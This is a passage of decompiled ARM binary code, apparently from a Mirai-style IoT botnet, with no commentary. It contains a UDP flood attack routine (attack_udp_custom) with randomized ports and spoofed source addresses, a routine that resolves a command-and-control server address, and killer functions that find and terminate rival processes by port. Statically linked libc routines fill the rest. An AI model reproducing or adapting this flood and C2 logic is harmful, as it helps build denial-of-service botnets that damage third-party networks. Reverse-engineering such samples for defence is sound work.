          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_custom @ 00012d00 ----

void attack_udp_custom(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  undefined4 *puVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  undefined4 *puVar7;
  int *piVar8;
  uint uVar9;
  uint uVar10;
  char *__s;
  uint uVar11;
  undefined4 uVar12;
  void *pvVar13;
  int __fd;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  size_t sVar14;
  int *piVar15;
  int iVar16;
  undefined4 *puVar17;
  char *__buf;
  sockaddr local_38;
  
  puVar7 = (undefined4 *)calloc(param_1,4);
  piVar8 = (int *)calloc(param_1,4);
  uVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar10 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar6 = attack_get_opt_int(param_3,param_4,0x1c,1);
  cVar3 = attack_get_opt_int(param_3,param_4,1);
  memset(&local_38,0,0x10);
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0x1e,0);
  if (uVar5 == 0xffff) {
    uVar12 = rand_next();
    __aeabi_uidivmod(uVar12,0xfbff);
    uVar5 = (ushort)((extraout_r1 + 0x400U & 0xff) << 8) |
            (ushort)(extraout_r1 + 0x400U >> 8) & 0xff;
  }
  else {
    uVar5 = uVar5 << 8 | uVar5 >> 8;
  }
  if (__s == (char *)0x0) {
    if (((uVar10 & 0xffff) == 1) && (uVar6 == 1)) {
      sVar14 = uVar9 & 0xffff;
    }
    else {
      uVar12 = rand_next();
      __aeabi_uidivmod(uVar12,(uint)uVar6 - (uVar10 & 0xffff));
      sVar14 = (uVar10 & 0xffff) + extraout_r1_00 & 0xffff;
    }
  }
  else {
    sVar14 = strlen(__s);
    sVar14 = sVar14 & 0xffff;
  }
  for (iVar16 = 0; iVar16 < (int)param_1; iVar16 = iVar16 + 1) {
    pvVar13 = calloc(0xffff,1);
    puVar7[iVar16] = pvVar13;
    uVar6 = uVar4 << 8 | uVar4 >> 8;
    if (uVar4 == 0xffff) {
      uVar12 = rand_next();
      __aeabi_uidivmod(uVar12,0xd8ef);
      uVar6 = (ushort)((extraout_r1_01 + 10000U & 0xff) << 8) |
              (ushort)(extraout_r1_01 + 10000U >> 8) & 0xff;
    }
    *(ushort *)param_2->sa_data = uVar6;
    __fd = socket(2,2,0x11);
    piVar8[iVar16] = __fd;
    if (__fd == -1) {
      return;
    }
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data._0_2_ = uVar5;
    bind(__fd,&local_38,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar10._0_2_ = param_2[1].sa_family;
      uVar10._2_1_ = param_2[1].sa_data[0];
      uVar10._3_1_ = param_2[1].sa_data[1];
      uVar9 = rand_next();
      uVar9 = (uVar9 >> param_2[1].sa_data[2]) +
              (uVar10 << 0x18 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
              uVar10 >> 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar9 * 0x1000000 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
           uVar9 >> 0x18;
    }
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  uVar11 = uVar11 & 0xff;
  piVar1 = piVar8;
  puVar2 = puVar7;
  do {
    do {
      puVar17 = puVar2;
      piVar15 = piVar1;
      piVar1 = piVar8;
      puVar2 = puVar7;
    } while (piVar15 == piVar8 + param_1);
    if (__s == (char *)0x0) {
      __buf = (char *)*puVar17;
      if (cVar3 != '\0') {
        rand_str(__buf,sVar14);
      }
      if (uVar11 == 0) goto LAB_00012f04;
      for (iVar16 = 0; iVar16 < (int)uVar11; iVar16 = iVar16 + 1) {
        send(*piVar15,__buf,sVar14,0x4000);
      }
    }
    else {
      sVar14 = strlen(__s);
      sVar14 = sVar14 & 0xffff;
      __buf = __s;
      if (uVar11 == 0) {
LAB_00012f04:
        send(*piVar15,__buf,sVar14,0x4000);
      }
      else {
        for (iVar16 = 0; iVar16 < (int)uVar11; iVar16 = iVar16 + 1) {
          send(*piVar15,__s,sVar14,0x4000);
        }
      }
    }
    piVar1 = piVar15 + 1;
    puVar2 = puVar17 + 1;
  } while( true );
}

// ---- huawei_kill @ 00012f40 ----

void huawei_kill(void)

{
  kill(*(__pid_t *)(DAT_00012f4c + 0x12f48),9);
  return;
}

// ---- teardown_connection @ 00012f74 ----

void teardown_connection(void)

{
  if (*(int *)(DAT_00012f98 + 0x12f7c) != -1) {
    close(*(int *)(DAT_00012f98 + 0x12f7c));
  }
  *(undefined4 *)(DAT_00012f9c + 0x12f90) = 0xffffffff;
  sleep(1);
  return;
}

// ---- resolve_cnc_addr @ 00012fa0 ----

void resolve_cnc_addr(undefined4 param_1,in_addr_t param_2)

{
  char *__cp;
  int iVar1;
  undefined1 *puVar2;
  undefined4 uVar3;
  int extraout_r1;
  int iVar4;
  in_addr local_14;
  
  local_14.s_addr = param_2;
  table_unlock_val(1);
  iVar4 = DAT_0001300c;
  __cp = (char *)table_retrieve_val(1,0);
  iVar1 = inet_aton(__cp,&local_14);
  if (iVar1 == 0) {
    puVar2 = (undefined1 *)resolv_lookup(__cp);
    table_lock_val(1);
    if (puVar2 != (undefined1 *)0x0) {
      iVar1 = *(int *)(puVar2 + 4);
      uVar3 = rand_next();
      __aeabi_uidivmod(uVar3,*puVar2);
      iVar4 = *(int *)(iVar4 + 0x12fb8 + DAT_00013010);
      *(undefined4 *)(iVar4 + 4) = *(undefined4 *)(iVar1 + extraout_r1 * 4);
      resolv_entries_free(puVar2);
      *(undefined2 *)(iVar4 + 2) = 0x2be2;
    }
  }
  else {
    iVar4 = *(int *)(iVar4 + 0x12fb8 + DAT_00013010);
    *(in_addr_t *)(iVar4 + 4) = local_14.s_addr;
    *(undefined2 *)(iVar4 + 2) = 0x2be2;
    table_lock_val(1);
  }
  return;
}

// ---- nvr_scanner_kill @ 000132c8 ----

void nvr_scanner_kill(void)

{
  kill(*(__pid_t *)(DAT_000132d4 + 0x132d0),9);
  return;
}

// ---- killer_kill_by_port @ 00013854 ----

int killer_kill_by_port(uint param_1)

{
  byte bVar1;
  size_t sVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  char *pcVar6;
  DIR *__dirp;
  undefined4 uVar7;
  ssize_t sVar8;
  DIR *__dirp_00;
  dirent64 *pdVar9;
  __pid_t __pid;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  int iVar13;
  int iVar14;
  uint uVar15;
  char acStack_224c [16];
  undefined2 local_223c;
  undefined2 local_223a;
  undefined1 local_2238;
  byte abStack_222c [516];
  char acStack_2028 [4096];
  char acStack_1028 [4100];
  
  memset(acStack_2028,0,0x1000);
  memset(acStack_1028,0,0x1000);
  memset(abStack_222c,0,0x201);
  memset(acStack_224c,0,0x10);
  util_itoa((param_1 & 0xff) << 8 | param_1 >> 8 & 0xff,0x10,&local_223c);
  sVar2 = util_strlen((char *)&local_223c);
  if (sVar2 == 2) {
    local_223a = local_223c;
    local_2238 = 0;
    local_223c = 0x3030;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar3 = open64((char *)(DAT_00013b80 + 0x138e8),0);
  if (iVar3 != -1) {
LAB_000138f6:
    iVar4 = util_fdgets(abStack_222c,0x200,iVar3);
    if (iVar4 != 0) {
      iVar4 = 0;
      pbVar11 = abStack_222c;
LAB_0001390e:
      if (*pbVar11 != 0) {
        if (*pbVar11 != 0x3a) goto LAB_0001390c;
        iVar14 = iVar4 + 2;
        do {
          iVar13 = iVar14;
          bVar1 = abStack_222c[iVar13];
          iVar14 = iVar13 + 1;
          uVar15 = bVar1 & 0xdf;
        } while ((bVar1 & 0xdf) != 0);
        abStack_222c[iVar13] = (byte)uVar15;
        pbVar11 = abStack_222c + iVar4 + 2;
        sVar2 = util_strlen((char *)pbVar11);
        iVar4 = util_stristr(pbVar11,sVar2,&local_223c);
        if (iVar4 != -1) {
          pbVar11 = abStack_222c + iVar14;
          uVar10 = uVar15;
          uVar12 = uVar15;
          while( true ) {
            pbVar5 = pbVar11;
            pbVar11 = pbVar5 + 1;
            bVar1 = *pbVar11;
            iVar14 = iVar14 + 1;
            if (bVar1 == 0) break;
            if ((bVar1 == 0x20) || (bVar1 == 9)) {
              uVar10 = 1;
            }
            else if (uVar10 != 0) {
              uVar15 = uVar15 + 1;
              if (uVar15 == 1) {
                if (pbVar5[2] == 0x41) {
                  uVar12 = uVar12 | 1;
                }
              }
              else if (uVar15 == 7) break;
              uVar10 = 0;
            }
          }
          iVar4 = iVar14;
          if (uVar12 != 0) {
            for (; bVar1 = abStack_222c[iVar4], (bVar1 & 0xdf) != 0; iVar4 = iVar4 + 1) {
            }
            pbVar11 = abStack_222c + iVar14;
            abStack_222c[iVar4] = bVar1 & 0xdf;
            sVar2 = util_strlen((char *)pbVar11);
            if ((int)sVar2 < 0x10) {
              util_strcpy(acStack_224c,pbVar11);
              goto LAB_000139b4;
            }
          }
        }
      }
      goto LAB_000138f6;
    }
LAB_000139b4:
    close(iVar3);
    sVar2 = util_strlen(acStack_224c);
    if (sVar2 != 0) {
      pcVar6 = (char *)table_retrieve_val(0xc,0);
      __dirp = opendir(pcVar6);
      if (__dirp == (DIR *)0x0) {
        iVar3 = 0;
      }
      else {
        iVar3 = 0;
        iVar4 = DAT_00013b84 + 0x13b7a;
        while ((pdVar9 = readdir64(__dirp), pdVar9 != (dirent64 *)0x0 && (iVar3 == 0))) {
          if ((byte)pdVar9->d_name[0] - 0x30 < 10) {
            pcVar6 = pdVar9->d_name;
            uVar7 = table_retrieve_val(0xc,0);
            util_strcpy(acStack_2028,uVar7);
            sVar2 = util_strlen(acStack_2028);
            util_strcpy(acStack_2028 + sVar2,pcVar6);
            sVar2 = util_strlen(acStack_2028);
            uVar7 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_2028 + sVar2,uVar7);
            sVar8 = readlink(acStack_2028,acStack_1028,0x1000);
            if (sVar8 != -1) {
              uVar7 = table_retrieve_val(0xc,0);
              util_strcpy(acStack_2028,uVar7);
              sVar2 = util_strlen(acStack_2028);
              util_strcpy(acStack_2028 + sVar2,pcVar6);
              sVar2 = util_strlen(acStack_2028);
              uVar7 = table_retrieve_val(0xe,0);
              util_strcpy(acStack_2028 + sVar2,uVar7);
              __dirp_00 = opendir(acStack_2028);
              if (__dirp_00 != (DIR *)0x0) {
                while ((pdVar9 = readdir64(__dirp_00), pdVar9 != (dirent64 *)0x0 && (iVar3 == 0))) {
                  util_zero(acStack_1028,0x1000);
                  uVar7 = table_retrieve_val(0xc,0);
                  util_strcpy(acStack_2028,uVar7);
                  sVar2 = util_strlen(acStack_2028);
                  util_strcpy(acStack_2028 + sVar2,pcVar6);
                  sVar2 = util_strlen(acStack_2028);
                  uVar7 = table_retrieve_val(0xe,0);
                  util_strcpy(acStack_2028 + sVar2,uVar7);
                  sVar2 = util_strlen(acStack_2028);
                  util_strcpy(acStack_2028 + sVar2,iVar4);
                  sVar2 = util_strlen(acStack_2028);
                  util_strcpy(acStack_2028 + sVar2,pdVar9->d_name);
                  sVar8 = readlink(acStack_2028,acStack_1028,0x1000);
                  if (sVar8 != -1) {
                    sVar2 = util_strlen(acStack_1028);
                    iVar14 = util_stristr(acStack_1028,sVar2,acStack_224c);
                    if (iVar14 != -1) {
                      iVar3 = 1;
                      __pid = util_atoi(pcVar6,10);
                      kill(__pid,9);
                    }
                  }
                }
                closedir(__dirp_00);
              }
            }
          }
        }
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xc);
      table_lock_val(0xd);
      table_lock_val(0xe);
      return iVar3;
    }
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
  }
  return 0;
LAB_0001390c:
  iVar4 = iVar4 + 1;
  pbVar11 = pbVar11 + 1;
  goto LAB_0001390e;
}

// ---- kill @ 00014a70 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  
  software_interrupt(0);
  if ((uint)__pid < 0xfffff000) {
    return __pid;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __abort_fork_reset_child @ 00014b28 ----

void __abort_fork_reset_child(void)

{
  pthread_rwlock_init((pthread_rwlock_t *)(DAT_00014b34 + 0x14b30),(pthread_rwlockattr_t *)0x0);
  return;
}

// ---- __isoc23_strtol @ 00015558 ----

void __isoc23_strtol(void)

{
  undefined4 in_cr0;
  undefined4 in_cr13;
  
  coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  ____strtol_l_internal();
  return;
}

// ---- __isoc23_strtol_l @ 0001597c ----

void __isoc23_strtol_l(void)

{
  ____strtol_l_internal();
  return;
}

// ---- __pthread_kill_implementation.constprop.0 @ 00015fe8 ----

int __pthread_kill_implementation_constprop_0(int param_1,undefined4 param_2)

{
  __pid_t _Var1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int *piVar6;
  bool bVar7;
  undefined4 in_cr0;
  undefined4 in_cr13;
  undefined1 auStack_24 [8];
  int local_1c;
  
  iVar3 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  local_1c = **(int **)(DAT_000160dc + 0x15ff8 + DAT_000160e0);
  if (param_1 == iVar3 + -0x4e0) {
    uVar5 = __libc_do_syscall(DAT_000160dc + 0x15ff8,param_2,0);
    _Var1 = getpid();
    uVar2 = __libc_do_syscall(_Var1,uVar5,param_2);
    if (uVar2 < 0xfffff001) {
      iVar3 = 0;
    }
    else {
      iVar3 = -uVar2;
    }
    goto LAB_0001606a;
  }
  __libc_do_syscall(0,DAT_000160e4 + 0x16018,auStack_24,8);
  piVar6 = (int *)(param_1 + 0x4c4);
  do {
    ExclusiveAccess(piVar6);
    bVar7 = *piVar6 == 0;
    if (!bVar7) goto LAB_0001603a;
    bVar7 = (bool)hasExclusiveAccess(piVar6);
  } while (!bVar7);
  *piVar6 = 1;
  DataMemoryBarrier(0x1b);
LAB_0001603a:
  if (!bVar7) {
    __lll_lock_wait_private(piVar6);
  }
  if (*(char *)(param_1 + 0x4c1) == '\0') {
    uVar5 = *(undefined4 *)(param_1 + 0x68);
    _Var1 = getpid();
    uVar2 = __libc_do_syscall(_Var1,uVar5,param_2);
    if (uVar2 < 0xfffff001) goto LAB_00016042;
    iVar3 = -uVar2;
  }
  else {
LAB_00016042:
    iVar3 = 0;
  }
  DataMemoryBarrier(0x1b);
  do {
    ExclusiveAccess(piVar6);
    iVar4 = *piVar6;
    bVar7 = (bool)hasExclusiveAccess(piVar6);
  } while (!bVar7);
  *piVar6 = 0;
  if (1 < iVar4) {
    __lll_lock_wake_private(piVar6);
  }
  __libc_do_syscall(2,auStack_24,0,8);
LAB_0001606a:
  if (**(int **)(DAT_000160e8 + 0x16072 + DAT_000160e0) == local_1c) {
    return iVar3;
  }
  __stack_chk_fail();
}

// ---- __pthread_kill_internal @ 00016114 ----

int __pthread_kill_internal(int param_1,undefined4 param_2)

{
  __pid_t _Var1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int *piVar6;
  bool bVar7;
  undefined4 in_cr0;
  undefined4 in_cr13;
  undefined1 auStack_24 [8];
  int iStack_1c;
  
  iVar3 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  iStack_1c = **(int **)(DAT_000160dc + 0x15ff8 + DAT_000160e0);
  if (param_1 == iVar3 + -0x4e0) {
    uVar5 = __libc_do_syscall(DAT_000160dc + 0x15ff8,param_2,0);
    _Var1 = getpid();
    uVar2 = __libc_do_syscall(_Var1,uVar5,param_2);
    if (uVar2 < 0xfffff001) {
      iVar3 = 0;
    }
    else {
      iVar3 = -uVar2;
    }
    goto LAB_0001606a;
  }
  __libc_do_syscall(0,DAT_000160e4 + 0x16018,auStack_24,8);
  piVar6 = (int *)(param_1 + 0x4c4);
  do {
    ExclusiveAccess(piVar6);
    bVar7 = *piVar6 == 0;
    if (!bVar7) goto LAB_0001603a;
    bVar7 = (bool)hasExclusiveAccess(piVar6);
  } while (!bVar7);
  *piVar6 = 1;
  DataMemoryBarrier(0x1b);
LAB_0001603a:
  if (!bVar7) {
    __lll_lock_wait_private(piVar6);
  }
  if (*(char *)(param_1 + 0x4c1) == '\0') {
    uVar5 = *(undefined4 *)(param_1 + 0x68);
    _Var1 = getpid();
    uVar2 = __libc_do_syscall(_Var1,uVar5,param_2);
    if (uVar2 < 0xfffff001) goto LAB_00016042;
    iVar3 = -uVar2;
  }
  else {
LAB_00016042:
    iVar3 = 0;
  }
  DataMemoryBarrier(0x1b);
  do {
    ExclusiveAccess(piVar6);
    iVar4 = *piVar6;
    bVar7 = (bool)hasExclusiveAccess(piVar6);
  } while (!bVar7);
  *piVar6 = 0;
  if (1 < iVar4) {
    __lll_lock_wake_private(piVar6);
  }
  __libc_do_syscall(2,auStack_24,0,8);
LAB_0001606a:
  if (**(int **)(DAT_000160e8 + 0x16072 + DAT_000160e0) == iStack_1c) {
    return iVar3;
  }
  __stack_chk_fail();
}

// ---- pthread_kill @ 00016118 ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0();
    return iVar1;
  }
  return 0x16;
}

// ---- __malloc_fork_lock_parent @ 00019ccc ----

void __malloc_fork_lock_parent(void)

{
  int *piVar1;
  int *piVar2;
  bool bVar3;
  
  if (*(char *)(DAT_00019d28 + 0x19cd7) == '\0') {
    return;
  }
  piVar1 = (int *)(DAT_00019d28 + 0x19cf2);
  do {
    ExclusiveAccess(piVar1);
    bVar3 = *piVar1 == 0;
    if (!bVar3) goto LAB_00019cee;
    bVar3 = (bool)hasExclusiveAccess(piVar1);
  } while (!bVar3);
  *piVar1 = 1;
  DataMemoryBarrier(0x1b);
LAB_00019cee:
  if (!bVar3) {
    __lll_lock_wait_private();
  }
  piVar2 = (int *)(DAT_00019d2c + 0x19cf8);
  piVar1 = piVar2;
LAB_00019cf8:
  do {
    ExclusiveAccess(piVar1);
    bVar3 = *piVar1 == 0;
    if (bVar3) {
      bVar3 = (bool)hasExclusiveAccess(piVar1);
      if (!bVar3) goto LAB_00019cf8;
      *piVar1 = 1;
      DataMemoryBarrier(0x1b);
    }
    if (!bVar3) {
      __lll_lock_wait_private(piVar1);
    }
    piVar1 = (int *)piVar1[0x111];
    if (piVar1 == piVar2) {
      return;
    }
  } while( true );
}

// ---- __malloc_fork_unlock_parent @ 00019d30 ----

void __malloc_fork_unlock_parent(void)

{
  bool bVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  
  if (*(char *)(DAT_00019d90 + 0x19d3b) == '\0') {
    return;
  }
  piVar3 = (int *)(DAT_00019d94 + 0x19d42);
  piVar4 = piVar3;
  do {
    DataMemoryBarrier(0x1b);
    do {
      ExclusiveAccess(piVar4);
      iVar2 = *piVar4;
      bVar1 = (bool)hasExclusiveAccess(piVar4);
    } while (!bVar1);
    *piVar4 = 0;
    if (1 < iVar2) {
      __lll_lock_wake_private(piVar4);
    }
    piVar4 = (int *)piVar4[0x111];
  } while (piVar4 != piVar3);
  DataMemoryBarrier(0x1b);
  piVar4 = (int *)(DAT_00019d98 + 0x19d8a);
  do {
    ExclusiveAccess(piVar4);
    iVar2 = *piVar4;
    bVar1 = (bool)hasExclusiveAccess(piVar4);
  } while (!bVar1);
  *piVar4 = 0;
  if (1 < iVar2) {
    __lll_lock_wake_private();
    return;
  }
  return;
}

// ---- __malloc_fork_unlock_child @ 00019d9c ----

void __malloc_fork_unlock_child(void)

{
  int iVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  bool bVar6;
  undefined4 in_cr0;
  undefined4 in_cr13;
  
  iVar1 = DAT_00019dfc;
  if (*(char *)(DAT_00019e00 + 0x19da7) == '\0') {
    return;
  }
  *(undefined4 *)(DAT_00019e00 + 0x19dba) = 0;
  iVar2 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  puVar5 = *(undefined4 **)(iVar2 + *(int *)(iVar1 + 0x19db4) + 4);
  if (puVar5 != (undefined4 *)0x0) {
    puVar5[0x113] = 1;
  }
  iVar1 = DAT_00019e0c;
  iVar2 = DAT_00019e04 + 0x19dcc;
  puVar3 = (undefined4 *)(DAT_00019e08 + 0x19dce);
  *(undefined4 *)(DAT_00019e04 + 0x19de0) = 0;
  puVar4 = puVar3;
  do {
    bVar6 = puVar5 != puVar4;
    *puVar4 = 0;
    if (bVar6) {
      puVar4[0x113] = 0;
      iVar2 = *(int *)(iVar1 + 0x19de4);
    }
    if (bVar6) {
      puVar4[0x112] = iVar2;
    }
    if (bVar6) {
      *(undefined4 **)(iVar1 + 0x19de4) = puVar4;
    }
    puVar4 = (undefined4 *)puVar4[0x111];
  } while (puVar4 != puVar3);
  *(undefined4 *)(malloc + DAT_00019e10 + 4) = 0;
  return;
}

// ---- fork @ 0001d7e4 ----
__pid_t fork(void)

{
  char cVar1;
  bool bVar2;
  int iVar3;
  undefined1 *puVar4;
  int iVar5;
  int *piVar6;
  undefined1 *puVar7;
  undefined4 uVar8;
  uint *puVar9;
  undefined4 *puVar10;
  int iVar11;
  int *piVar12;
  uint uVar13;
  int *piVar14;
  int *piVar15;
  int iVar16;
  undefined4 *puVar17;
  undefined4 uVar18;
  int *piVar19;
  int *piVar20;
  undefined4 in_cr0;
  undefined4 in_cr13;
  undefined8 uVar21;
  undefined1 auStack_b0 [132];
  int local_2c;
  
  cVar1 = *(char *)(DAT_0001dba8 + 0x1d7ee);
  iVar16 = DAT_0001dbb4 + 0x1d802;
  bVar2 = cVar1 == '\0';
  local_2c = **(int **)(DAT_0001dbac + 0x1d7f8 + DAT_0001dbb0);
  uVar21 = __run_prefork_handlers(bVar2,DAT_0001dbac + 0x1d7f8,0);
  uVar8 = (undefined4)((ulonglong)uVar21 >> 0x20);
  puVar4 = (undefined1 *)uVar21;
  if (cVar1 == '\0') {
    puVar7 = puVar4;
    if (*(int *)(iVar16 + DAT_0001dbdc) != 0) {
      puVar7 = auStack_b0;
    }
    _IO_proc_file_chain_lock(puVar7);
    _IO_list_lock();
    if (*(int *)(iVar16 + DAT_0001dbe0) == 0) {
      iVar5 = _Fork();
      if (iVar5 != 0) {
        iVar11 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
        uVar18 = *(undefined4 *)(iVar11 + *(int *)(DAT_0001dba4 + 0x1db20));
        goto LAB_0001daee;
      }
      iVar5 = *(int *)(DAT_0001dc10 + 0x1da7c);
    }
    else {
      __malloc_fork_lock_parent();
      iVar5 = _Fork();
      if (iVar5 != 0) {
        iVar11 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
        uVar18 = *(undefined4 *)(iVar11 + *(int *)(DAT_0001dba0 + 0x1daea));
LAB_0001daee:
        if (*(int *)(iVar16 + DAT_0001dc14) != 0) {
          __malloc_fork_unlock_parent();
        }
        _IO_list_unlock();
        _IO_proc_file_chain_unlock();
        goto LAB_0001da34;
      }
      iVar5 = *(int *)(DAT_0001dbe4 + 0x1d99c);
    }
    *(int *)(DAT_0001dbe8 + 0x1d9a6) = iVar5 + 4;
    iVar5 = DAT_0001dbf0;
    *(undefined4 *)(DAT_0001dbec + 0x1d9ae) = 1;
    puVar10 = (undefined4 *)(DAT_0001dbf4 + 0x1d9b8);
    **(undefined4 **)(iVar16 + iVar5) = 0;
    *puVar10 = 0;
    if (*(int *)(iVar16 + DAT_0001dc00) != 0) {
      __getrandom_fork_subprocess();
    }
    if (*(int *)(iVar16 + DAT_0001dc04) != 0) {
      __abort_fork_reset_child();
    }
    if (*(int *)(iVar16 + DAT_0001dc08) != 0) {
      __malloc_fork_unlock_child();
    }
    for (iVar5 = _IO_iter_begin(); iVar11 = _IO_iter_end(), iVar5 != iVar11;
        iVar5 = _IO_iter_next(iVar5)) {
      puVar9 = (uint *)_IO_iter_file(iVar5);
      if ((*puVar9 & 0x8000) == 0) {
        iVar11 = _IO_iter_file(iVar5);
        puVar10 = *(undefined4 **)(iVar11 + 0x48);
        *puVar10 = 0;
        puVar10[1] = 0;
        puVar10[2] = 0;
      }
    }
    _IO_list_resetlock();
    _IO_proc_file_chain_resetlock();
  }
  else {
    iVar5 = _Fork();
    if (iVar5 != 0) {
      iVar11 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
      uVar18 = *(undefined4 *)(iVar11 + *(int *)(DAT_0001db98 + 0x1da30));
LAB_0001da34:
      __run_postfork_handlers(2,bVar2,puVar4,uVar8);
      if (iVar5 < 0) {
        *(undefined4 *)(iVar11 + *(int *)(DAT_0001db9c + 0x1da4a)) = uVar18;
      }
      goto LAB_0001da4e;
    }
    *(int *)(DAT_0001dbb8 + 0x1d82c) = *(int *)(DAT_0001dbb8 + 0x1d82c) + 4;
  }
  iVar5 = DAT_0001dbc0;
  puVar10 = *(undefined4 **)(iVar16 + DAT_0001dbbc);
  *puVar10 = 0;
  puVar10[1] = 0;
  puVar10[4] = 0;
  puVar10[5] = 0;
  puVar10[2] = 0;
  puVar10[3] = 1;
  puVar10 = *(undefined4 **)(iVar16 + iVar5);
  *puVar10 = 0;
  puVar10[1] = 0;
  puVar10[2] = 0;
  puVar10[4] = 0;
  puVar10[5] = 0;
  iVar5 = DAT_0001dbc4;
  puVar10[3] = 1;
  iVar11 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  puVar9 = *(uint **)(iVar16 + iVar5);
  uVar13 = *puVar9;
  if (uVar13 == 0) {
    piVar12 = *(int **)(iVar16 + DAT_0001dbc8);
    piVar15 = (int *)*piVar12;
  }
  else {
    piVar6 = (int *)(uVar13 & 0xfffffffe);
    if ((int)(uVar13 << 0x1f) < 0) {
      piVar12 = *(int **)(iVar16 + DAT_0001dbc8);
      piVar15 = (int *)*piVar12;
      piVar19 = (int *)piVar15[1];
      piVar14 = piVar12;
      piVar20 = piVar15;
      if (piVar19 == piVar12) {
        piVar14 = *(int **)(iVar16 + DAT_0001dbd8);
        piVar20 = (int *)*piVar14;
        piVar19 = (int *)piVar20[1];
        if (piVar19 == piVar14) goto LAB_0001db10;
      }
      if (piVar6 != piVar19) {
        __libc_assert_fail(DAT_0001dc24 + 0x1db90,DAT_0001dc20 + 0x1db8e,0x55,DAT_0001dc1c + 0x1db8c
                          );
      }
      *piVar6 = (int)piVar20;
      piVar6[1] = (int)piVar14;
      *piVar14 = (int)piVar6;
      piVar15 = (int *)*piVar12;
    }
    else {
      iVar5 = *piVar6;
      piVar6 = (int *)piVar6[1];
      *(int **)(iVar5 + 4) = piVar6;
      *piVar6 = iVar5;
      piVar12 = *(int **)(iVar16 + DAT_0001dbc8);
      piVar15 = (int *)*piVar12;
    }
LAB_0001db10:
    *puVar9 = 0;
  }
  if (piVar15 == piVar12) {
    puVar17 = *(undefined4 **)(iVar16 + DAT_0001dbd4);
    puVar10 = (undefined4 *)*puVar17;
    if (puVar10 != puVar17) goto LAB_0001d8d8;
  }
  else {
    do {
      iVar5 = DAT_0001dbcc;
      if ((int *)(iVar11 + -0x4e0) != piVar15 + -0x18) {
        piVar15[2] = 0;
        iVar3 = piVar15[0x6a];
        **(int **)(iVar16 + iVar5) = piVar15[0x91] + **(int **)(iVar16 + iVar5);
        if ((char)iVar3 != '\0') {
          piVar6 = piVar15 + 0x4a;
          memset(piVar15 + 10,0,0x100);
          *(undefined1 *)(piVar15 + 0x6a) = 0;
          do {
            piVar6 = piVar6 + 1;
            if ((void *)*piVar6 != (void *)0x0) {
              memset((void *)*piVar6,0,0x100);
              *(undefined1 *)(piVar15 + 0x6a) = 1;
            }
          } while (piVar15 + 0x69 != piVar6);
        }
        if (*(int *)(iVar16 + DAT_0001dbd0) != 0) {
          __getrandom_reset_state(piVar15 + -0x18);
        }
      }
      piVar15 = (int *)*piVar15;
    } while (piVar15 != piVar12);
    puVar17 = *(undefined4 **)(iVar16 + DAT_0001dbd4);
    puVar10 = (undefined4 *)*puVar17;
    if (puVar10 != puVar17) {
LAB_0001d8d8:
      iVar5 = *(int *)(iVar16 + DAT_0001dbd0);
      do {
        if ((int *)(iVar11 + -0x4e0) != puVar10 + -0x18 && iVar5 != 0) {
          __getrandom_reset_state();
        }
        puVar10 = (undefined4 *)*puVar10;
      } while (puVar10 != puVar17);
    }
    if ((int *)*piVar12 != piVar12) {
      piVar15 = *(int **)(iVar16 + DAT_0001dbd8);
      ((int *)*piVar12)[1] = (int)piVar15;
      piVar6 = (int *)piVar12[1];
      iVar16 = *piVar15;
      *piVar6 = iVar16;
      *(int **)(iVar16 + 4) = piVar6;
      *piVar15 = *piVar12;
    }
  }
  cVar1 = *(char *)(iVar11 + -0x2d6);
  piVar15 = (int *)(iVar11 + -0x480);
  iVar16 = *piVar15;
  piVar6 = *(int **)(iVar11 + -0x47c);
  *(int **)(iVar16 + 4) = piVar6;
  *piVar6 = iVar16;
  *piVar12 = (int)piVar12;
  piVar12[1] = (int)piVar12;
  *puVar17 = puVar17;
  puVar17[1] = puVar17;
  if (cVar1 == '\0') {
    *piVar15 = (int)piVar12;
